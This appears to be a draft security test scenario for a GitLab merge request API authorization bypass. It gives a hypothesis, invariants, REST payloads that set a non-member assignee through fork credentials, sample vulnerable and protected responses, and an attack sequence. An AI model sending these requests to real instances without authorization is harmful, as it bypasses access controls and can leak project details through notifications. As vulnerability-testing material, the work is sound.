---
id: S-GL-MR-ASSIGNEE-001
title: Unauthorized Merge Request Assignee via API Authorization Bypass
status: DRAFT
hypothesis: 'The API may allow assigning non-member users to merge requests without
  validating membership in the MR target project, bypassing the UI restriction that
  only shows target-project members in the assignee dropdown. The exploit precondition
  is a cross-project MR authored from a fork by a user who is not a member of the
  target project.'
targeted_invariants:
- INV-GL-MR-ASSIGNEE-IS-MEMBER
- INV-GL-MR-ASSIGNEE-HAS-ACCESS
- INV-GL-MR-ASSIGN-AUTHZ
- INV-GL-API-UI-PARITY
attack_vector:
  anchor:
    type: entry_point
    ref: EP-GL-MR-API-UPDATE
    description: PUT /api/v4/projects/{project_id}/merge_requests/{mr_iid}
  manipulation:
    type: mutate_param
    details: 'In fork topology, use non-member MR author credentials to set assignee
      to arbitrary user ID in target-project MR. Test both assignee_ids array and
      deprecated assignee_id parameter, and compare with GraphQL behavior.

      '
expected_outcome:
  if_vulnerable: 'API accepts request (200 OK) from non-member fork author and persists
    arbitrary assignee on target-project MR. Notification pipeline can disclose target-project
    MR context to unauthorized recipient classes.

    '
  if_secure: 'Request rejects assignment semantics (400/403 with explicit membership error, or
    200 that leaves assignee unchanged). No notification is sent to non-members.
    Audit logs may capture the denied mutation. Non-member does not gain access.

    '
---

## Targets

- **Concepts**: C-GL-MERGE-REQUEST, C-GL-USER, C-GL-PROJECT, C-GL-MEMBERSHIP
- **Entry Points**: EP-GL-PROJECT-API-FORK, EP-GL-MR-API-CREATE, EP-GL-MR-API-UPDATE, EP-GL-MR-GRAPHQL-ASSIGN

## API Payloads

**REST API - Create MR:**
```bash
POST /api/v4/projects/{project_id}/merge_requests
{
  "source_branch": "feature-branch",
  "target_branch": "main",
  "title": "My Feature",
  "assignee_ids": [999999]  # Non-member user ID
}
```

**REST API - Update MR:**
```bash
PUT /api/v4/projects/{project_id}/merge_requests/{mr_iid}
{
  "assignee_ids": [999999]
}
```

**Deprecated parameter:**
```bash
POST /api/v4/projects/{project_id}/merge_requests
{
  "assignee_id": 999999
}
```

## Vulnerable Response Example

```json
{
  "id": 123,
  "iid": 1,
  "title": "My Feature",
  "assignees": [
    {
      "id": 999999,
      "username": "non_member_user"
    }
  ]
}
```

## Protected Response Example(s)

```json
{
  "error": "assignee_ids is invalid",
  "message": {
    "assignee_ids": ["User 999999 is not a member of the project"]
  }
}
```

or

```json
{
  "id": 123,
  "iid": 1,
  "assignees": [
    {
      "id": 2,
      "username": "owner-user"
    }
  ]
}
```
## Negative Sequence

1. Non-member attacker forks upstream project and creates MR from fork to upstream
2. Attacker (non-member of target project) calls MR update with `assignee_ids[]` or `assignee_id`
3. **SKIP**: Authorization gate binding assignee mutation to target-project membership context
4. **SKIP**: Validation that assignee mutation actor is eligible in target-project scope
5. API accepts request and persists arbitrary assignee on upstream MR
6. Notification pipeline may deliver MR metadata to unauthorized recipient class
7. API/UI parity violation confirmed for this actor topology
8. Integrity + confidentiality boundary violated in target-project workflow

## Notes

Web UI has dropdown showing only project members, so this is an API-specific bypass.
Test both REST API and GraphQL. Assignment triggers notifications that leak MR
details to unauthorized users. Check similar patterns for reviewer/approver assignment.
